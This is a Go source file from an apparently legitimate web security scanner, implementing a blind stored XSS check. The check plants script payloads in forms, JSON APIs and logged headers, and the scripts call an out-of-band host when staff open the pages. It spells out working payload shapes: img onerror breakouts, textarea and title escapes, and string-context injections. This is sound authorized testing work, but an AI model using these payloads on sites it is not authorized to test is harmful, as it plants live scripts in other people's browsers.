package xss

import (
	"context"
	"crypto/rand"
	"fmt"
	"math/big"
	"net/http"
	"net/url"
	"slices"
	"strconv"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/htmlx"
	"github.com/adcaudill/yawast2/internal/httpx"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/internal/oob"
	"github.com/adcaudill/yawast2/internal/storing"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(Blind{}) }

const ruleBlind = "inject.xss.blind"

// Blind finds stored XSS that runs where the scan can't look: a support
// queue, a moderation page, a log viewer, another application that reads
// the same data. Each input that stores is given a script that asks for an
// image at a host of its own on the out-of-band server (--oob), so whoever
// opens the page that shows it, with a browser, reports it.
//
// It's a live script left on the site, run by its staff's browsers, so:
//
//   - It runs only at --level dangerous, with --oob.
//   - It asks for an image and nothing else: no script is loaded from the
//     out-of-band server (which may be someone else's), and nothing is read
//     but the address of the page it runs on, without its query string.
//   - Its strings leave a page's own scripts valid, and it never sends
//     </script>, which would end one in a page that isn't vulnerable
//     otherwise.
//   - Records that forms edit keep their values, with the script after
//     them, and are put back when the scan stops listening.
//
// A request proves the script ran only when it holds a product the script
// worked out: a gateway that looks up or fetches every address it sees in
// a message doesn't.
type Blind struct{}

// Meta describes the check.
func (Blind) Meta() engine.Meta {
	return engine.Meta{
		ID:   "inject.xss.blind",
		Name: "Blind cross-site scripting",
		Description: "With --oob: submits, through each form, query, and JSON body that may store something, and in the " +
			"headers applications log, a script that asks for an image on the out-of-band server and names the page it runs " +
			"on (without its query), so stored XSS on a page the scan can't open (a support queue, a log viewer) is reported " +
			"when someone opens it. Nothing else is read or loaded. Edited records are put back at the end of the scan; new " +
			"ones stay, and are listed.",
		Phase:         engine.PhaseWrite,
		After:         []string{"inject.xss.stored"}, // fields it proves need no script left in them
		Intrusiveness: engine.Dangerous,
		Tags:          []string{"injection", "xss", "stored"},
		Rules:         []string{ruleBlind},
	}
}

// blindHeaders are the request headers applications log and show.
var blindHeaders = []string{"User-Agent", "Referer", "X-Forwarded-For"}

// maxBlindText is the length a one-line field with no maximum of its own is
// taken to hold (a database column's usual one).
const maxBlindText = 255

// Run stores the scripts.
func (Blind) Run(ctx context.Context, env *engine.Env) error {
	if !env.Allows(engine.Dangerous) {
		return nil
	}
	if env.Settings.OOB == nil {
		env.Note("blind cross-site scripting wasn't tested: it needs --oob, where the script that runs reports itself")
		return nil
	}
	b := &blindRun{env: env, store: storing.New(env), proven: engine.Slice(env.KB, provenStored)}
	// Other checks may have made as many records with a form as a scan may.
	ctx = httpx.WithExtraRecords(ctx)
	b.headers(ctx)
	for i, sub := range storing.MapOf(ctx, env).Submissions(env) {
		if err := ctx.Err(); err != nil {
			b.finish()
			return err
		}
		if i >= storing.MaxPlanted {
			break
		}
		b.submit(ctx, sub)
	}
	b.finish()
	return nil
}

type blindRun struct {
	env    *engine.Env
	store  *storing.Store
	proven []string // provenStored
	left   []string // submissions whose records stay
	edited []edited
}

// edited is a record a script was added to, and how to put it back.
type edited struct {
	what    string
	putBack func(context.Context) bool
}

// finish notes what was left, and where, and has the edited records put
// back once the scan has stopped listening.
func (b *blindRun) finish() {
	if len(b.left) > 0 {
		b.env.Note("blind cross-site scripting testing (--level dangerous) left scripts through: " +
			strings.Join(storing.SortedUnique(b.left), ", ") + "; each asks the out-of-band server for an image when a page " +
			"that doesn't encode it is opened, and is reported only until the scan ends (--oob-wait); remove what it left " +
			`(text with "yw" and "new(Image)")`)
	}
	if len(b.edited) > 0 {
		b.env.AtEnd(func(ctx context.Context) string {
			var back, not []string
			for _, e := range slices.Backward(b.edited) {
				if e.putBack(ctx) {
					back = append(back, e.what)
				} else {
					not = append(not, e.what)
				}
			}
			note := "blind cross-site scripting testing added a script to records and "
			if len(back) > 0 {
				note += "put them back at the end of the scan: " + strings.Join(storing.SortedUnique(back), ", ")
			}
			if len(not) > 0 {
				if len(back) > 0 {
					note += "; it "
				}
				note += "couldn't put back: " + strings.Join(storing.SortedUnique(not), ", ") +
					`; remove the scripts in them (text with "yw" and "new(Image)")`
			}
			return note
		})
	}
}

// script is one input's script, with a host of its own.
type script struct {
	host string
	a, b int64 // what the script multiplies, to show it ran
	sent *inject.OOBProbe
	// payload is what was sent.
	payload string
}

// code asks for the image. It holds no quotes, spaces, or '>', so it works
// in an unquoted attribute and in either kind of string.
func (s *script) code(page bool) string {
	c := fmt.Sprintf("new(Image)().src=`//%s/`+%d*%d", s.host, s.a, s.b)
	if page {
		c += "+`?`+origin+location.pathname"
	}
	return c
}

// markup runs in page text, in an attribute of either quote, and in a
// title or text area, whose ends come first.
func (s *script) markup(page, ends bool) string {
	end := ""
	if ends {
		end = "</textarea></title>"
	}
	return `'">` + end + `<img src onerror=` + s.code(page) + `>`
}

// inString runs in a script's string of either quote, and leaves the
// script valid: in one, the other's part is text.
func (s *script) inString(page bool) string {
	c := "(" + s.code(page) + ")"
	return `'-` + c + `-'"-` + c + `-"`
}

// blindForm is what a value is tried as.
type blindForm int

const (
	asMarkup blindForm = iota
	asString
	asBoth // in one value: strings, then markup, valid in each
)

// fit is the most telling payload of form that fits in room characters, ""
// when none does.
func (s *script) fit(form blindForm, room int) string {
	mark := "yw" + inject.Letters(6)
	var tries []string
	markups := []string{s.markup(true, true), s.markup(true, false), s.markup(false, false)}
	switch form {
	case asMarkup:
		tries = markups
	case asString:
		tries = []string{s.inString(true), s.inString(false)}
	case asBoth:
		// The strings end valid, then the markup: its quotes would open
		// new ones in a script, so they're left to the strings'.
		tries = append([]string{s.inString(true) + strings.TrimPrefix(s.markup(true, true), `'"`)}, markups...)
	}
	for _, t := range tries {
		if len(mark)+len(t) <= room {
			return mark + t
		}
	}
	return ""
}

// script returns a new script for the input at loc, stored by what by
// says, or nil without an out-of-band session.
func (b *blindRun) script(loc finding.Location, by string) *script {
	s := &script{a: 100 + number(900), b: 100 + number(900), sent: &inject.OOBProbe{}}
	host, ok := b.env.OOBHost(func(is []oob.Interaction) (finding.Finding, bool) {
		page, hit, ran := s.ran(is)
		if !ran {
			return finding.Finding{}, false
		}
		data := map[string]string{
			"stored_by": by,
			"why": "the script stored through this input ran in a browser: the request holds " +
				strconv.FormatInt(s.a*s.b, 10) + ", which it worked out (" + fmt.Sprintf("%d*%d", s.a, s.b) + ")",
		}
		if page != "" {
			data["ran_on"] = page
		}
		ev := inject.OOBEvidence(s.sent, s.payload, []oob.Interaction{hit}, data)
		ev.Data["technique"] = "out-of-band (blind)"
		return finding.Finding{RuleID: ruleBlind, Confidence: finding.ConfidenceCertain, Location: loc, Evidence: ev}, true
	})
	if !ok {
		return nil
	}
	s.host = host
	return s
}

// ran reports whether one of is was sent by the script, which one, and the
// page the script says it ran on.
func (s *script) ran(is []oob.Interaction) (page string, hit oob.Interaction, ok bool) {
	want := "/" + strconv.FormatInt(s.a*s.b, 10)
	for _, i := range is {
		line, _, _ := strings.Cut(strings.TrimLeft(i.RawRequest, "\r\n"), "\n")
		parts := strings.Fields(line)
		if !strings.HasPrefix(strings.ToLower(i.Protocol), "http") || len(parts) < 2 {
			continue
		}
		p, q, _ := strings.Cut(parts[1], "?")
		if p != want {
			continue
		}
		if u, err := url.Parse(q); err == nil && (u.Scheme == "http" || u.Scheme == "https") && u.Host != "" {
			page = u.String()
		}
		return page, i, true
	}
	return "", oob.Interaction{}, false
}

func number(n int64) int64 {
	v, _ := rand.Int(rand.Reader, big.NewInt(n))
	return v.Int64()
}

// headers sends the scripts in the headers applications log, to the target
// and to a page that isn't there (error logs).
func (b *blindRun) headers(ctx context.Context) {
	missing := b.env.Target.ResolveReference(&url.URL{Path: "/yw" + inject.Letters(8)})
	sent := false
	for _, u := range []*url.URL{b.env.Target, missing} {
		for _, h := range blindHeaders {
			if ctx.Err() != nil {
				return
			}
			s := b.script(finding.Location{URL: u.String(), Method: http.MethodGet, Parameter: h, ParameterIn: "header"}, "GET "+u.Path)
			if s == nil {
				return
			}
			s.payload = s.fit(asMarkup, maxBlindText)
			req, err := http.NewRequestWithContext(ctx, http.MethodGet, u.String(), nil)
			if err != nil || s.payload == "" {
				continue
			}
			req.Header.Set(h, s.payload)
			if ex, err := b.env.HTTP.Do(req); err == nil {
				s.sent.Sent(ex)
				sent = true
			}
		}
	}
	if sent {
		b.left = append(b.left, "the "+strings.Join(blindHeaders, ", ")+" headers (the site's logs)")
	}
}

// submit stores scripts through sub: as markup and as strings, a record
// each; or, where it edits a record, after the record's own values.
func (b *blindRun) submit(ctx context.Context, sub *storing.Submission) {
	fields, ok := b.store.Prepare(ctx, sub)
	if !ok {
		return
	}
	var points []inject.Point
	for _, p := range sub.Points {
		if sub.Kind == "json" && fields[p.Name].Name == "" {
			// Its values are the record's: an account's name is left, as in
			// a form.
			fields = withField(fields, htmlx.Field{Name: p.Name, Value: p.Value})
		}
		f, known := fields[p.Name]
		if storing.Leave(p, fields) || slices.Contains(b.proven, sub.String()+" "+p.Name) ||
			(sub.Kind == "form" && known && !storing.TextTypes[f.Type]) {
			continue
		}
		points = append(points, p)
	}
	if len(points) == 0 {
		return
	}
	if sub.Kind == "json" {
		b.submitJSON(ctx, sub, points)
		return
	}
	if sub.Kind == "form" && sub.Points[0].Restore != nil {
		b.edit(ctx, sub, points, fields)
		return
	}
	for _, form := range []blindForm{asMarkup, asString} {
		values, scripts := b.values(sub, points, fields, form, false)
		if len(values) == 0 || ctx.Err() != nil {
			continue
		}
		ex, _ := b.store.Submit(ctx, sub, values)
		if ex != nil && (ex.Response.StatusCode < 400 || ex.Response.StatusCode >= 500) {
			b.left = append(b.left, sub.String())
		}
		for _, s := range scripts {
			s.sent.Sent(ex)
		}
	}
}

func withField(fields map[string]htmlx.Field, f htmlx.Field) map[string]htmlx.Field {
	if fields == nil {
		fields = map[string]htmlx.Field{}
	}
	fields[f.Name] = f
	return fields
}

// values makes a script for each point, after the field's own value when
// keep is set.
func (b *blindRun) values(sub *storing.Submission, points []inject.Point, fields map[string]htmlx.Field, form blindForm, keep bool) (map[string]string, []*script) {
	values := map[string]string{}
	var scripts []*script
	for _, p := range points {
		f := fields[p.Name]
		room, own := f.MaxLength, ""
		if keep {
			own = original(sub, f)
		}
		as := form
		switch {
		case room > 0:
		case f.Type == "textarea":
			room = len(own) + 4096
			if keep {
				as = asBoth
			}
		default:
			room = maxBlindText
		}
		s := b.script(finding.Location{URL: p.URL.String(), Method: p.Method, Parameter: p.Name, ParameterIn: string(p.Location)}, sub.String())
		if s == nil {
			return nil, nil
		}
		payload := s.fit(as, room-len(own))
		if payload == "" {
			continue
		}
		s.payload = own + payload
		values[p.Name] = s.payload
		scripts = append(scripts, s)
	}
	return values, scripts
}

// original is an edit form's field as the crawl found it: other checks'
// values may be in it by now.
func original(sub *storing.Submission, f htmlx.Field) string {
	if r := sub.Points[0].Restore; r.Has(f.Name) {
		return r.Get(f.Name)
	}
	return f.Value
}

// edit adds a script to the values of the record sub edits, and has them
// put back at the end of the scan.
func (b *blindRun) edit(ctx context.Context, sub *storing.Submission, points []inject.Point, fields map[string]htmlx.Field) {
	values, scripts := b.values(sub, points, fields, asMarkup, true)
	if len(values) == 0 {
		return
	}
	own := map[string]string{}
	for name, f := range fields {
		if storing.TextTypes[f.Type] {
			own[name] = original(sub, f)
		}
	}
	ex, _ := b.store.SubmitAsShown(ctx, sub, values)
	for _, s := range scripts {
		s.sent.Sent(ex)
	}
	if ex != nil && ex.Response.StatusCode >= 400 && ex.Response.StatusCode < 500 {
		return // refused
	}
	b.edited = append(b.edited, edited{sub.String(), func(ctx context.Context) bool {
		ex, _ := b.store.SubmitAsShown(httpx.WithoutCreationBudget(ctx), sub, own)
		return ex != nil && ex.Response.StatusCode < 400
	}})
}

// submitJSON stores a script through each point of an API request. A
// record that PUT or PATCH updates is put back.
func (b *blindRun) submitJSON(ctx context.Context, sub *storing.Submission, points []inject.Point) {
	updates := sub.Method == http.MethodPut || sub.Method == http.MethodPatch
	for _, p := range points {
		if ctx.Err() != nil {
			return
		}
		if _, err := strconv.ParseFloat(p.Value, 64); err == nil || p.Value == "true" || p.Value == "false" {
			continue // a number or a switch, not text
		}
		s := b.script(finding.Location{URL: p.URL.String(), Method: p.Method, Parameter: p.Name, ParameterIn: string(p.Location)}, sub.String())
		if s == nil {
			return
		}
		s.payload = s.fit(asBoth, 4096)
		if updates {
			s.payload = p.Value + s.payload
		}
		ex, err := b.store.SendJSON(ctx, p, s.payload)
		if err != nil {
			continue
		}
		s.sent.Sent(ex)
		if st := ex.Response.StatusCode; st >= 400 && st < 500 {
			continue
		}
		if !updates {
			b.left = append(b.left, sub.String())
			continue
		}
		b.edited = append(b.edited, edited{sub.String() + " (" + p.Name + ")", func(ctx context.Context) bool {
			ex, err := b.store.SendJSON(httpx.WithoutCreationBudget(ctx), p, p.Value)
			return err == nil && ex.Response.StatusCode < 400
		}})
	}
}
